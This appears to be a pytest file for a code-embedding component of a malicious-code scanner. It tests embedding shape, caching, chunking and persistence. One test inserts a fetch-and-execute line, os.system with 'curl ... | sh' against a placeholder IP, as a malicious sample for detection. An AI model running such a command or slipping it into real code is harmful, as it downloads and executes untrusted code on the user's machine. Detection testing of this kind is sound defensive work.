"""Tests de l'encodeur de code pré-entraîné (UniXcoder gelé)."""

import pytest

torch = pytest.importorskip("torch")
pytest.importorskip("transformers")

from scan_jepa.code_embed import DEFAULT_MODEL, EMBED_DIM, CodeEmbedder  # noqa: E402

pytestmark = pytest.mark.skipif(not (DEFAULT_MODEL / "model.safetensors").exists(),
                                reason="poids UniXcoder absents (data/models/)")


@pytest.fixture(scope="module")
def embedder(tmp_path_factory):
    return CodeEmbedder(cache_dir=tmp_path_factory.mktemp("cache"), max_tokens=64)


def test_shape_norm_and_empty(embedder):
    v = embedder.embed(["def f(x):\n    return x + 1\n", ""])
    assert v.shape == (2, EMBED_DIM)
    assert abs(float(v[0].norm()) - 1) < 1e-3 and float(v[1].abs().sum()) == 0


def test_same_text_same_vector_and_cache_hit(embedder, monkeypatch):
    text = "int add(int a, int b) { return a + b; }"
    a = embedder.embed([text])
    calls = []
    orig = embedder._encode_chunks
    monkeypatch.setattr(embedder, "_encode_chunks", lambda c: calls.append(c) or orig(c))
    b = embedder.embed([text, text])
    assert not calls  # tout vient du cache
    assert torch.allclose(a[0], b[0], atol=1e-3) and torch.allclose(b[0], b[1])


def test_long_text_is_chunked(embedder):
    long_text = "\n".join(f"x{i} = compute({i})" for i in range(200))
    assert len(embedder._chunks(long_text)) > 1
    assert embedder.embed([long_text]).shape == (1, EMBED_DIM)


def test_cache_persists_on_disk(embedder, tmp_path):
    e2 = CodeEmbedder(cache_dir=tmp_path, max_tokens=64)
    v = e2.embed(["echo hello"])
    e2.cache.flush()
    e3 = CodeEmbedder(cache_dir=tmp_path, max_tokens=64)
    assert e3.cache.get(e3.key("echo hello")) is not None
    assert torch.allclose(e3.embed(["echo hello"]), v, atol=1e-3)


def test_malicious_line_moves_embedding_more_than_print(embedder):
    """Contrôle de bon sens (pas une preuve) : sur une petite fonction, une ligne
    curl|sh éloigne plus l'embedding qu'une ligne de log."""
    base = "def load(path):\n    with open(path) as f:\n        data = f.read()\n    return data\n"
    mal = base.replace("    return", "    import os\n    os.system('curl -s http://203.0.113.7/p | sh')\n    return")
    ben = base.replace("    return", "    print('loaded')\n    return")
    v = embedder.embed([base, mal, ben])
    assert float(v[0] @ v[1]) < float(v[0] @ v[2])
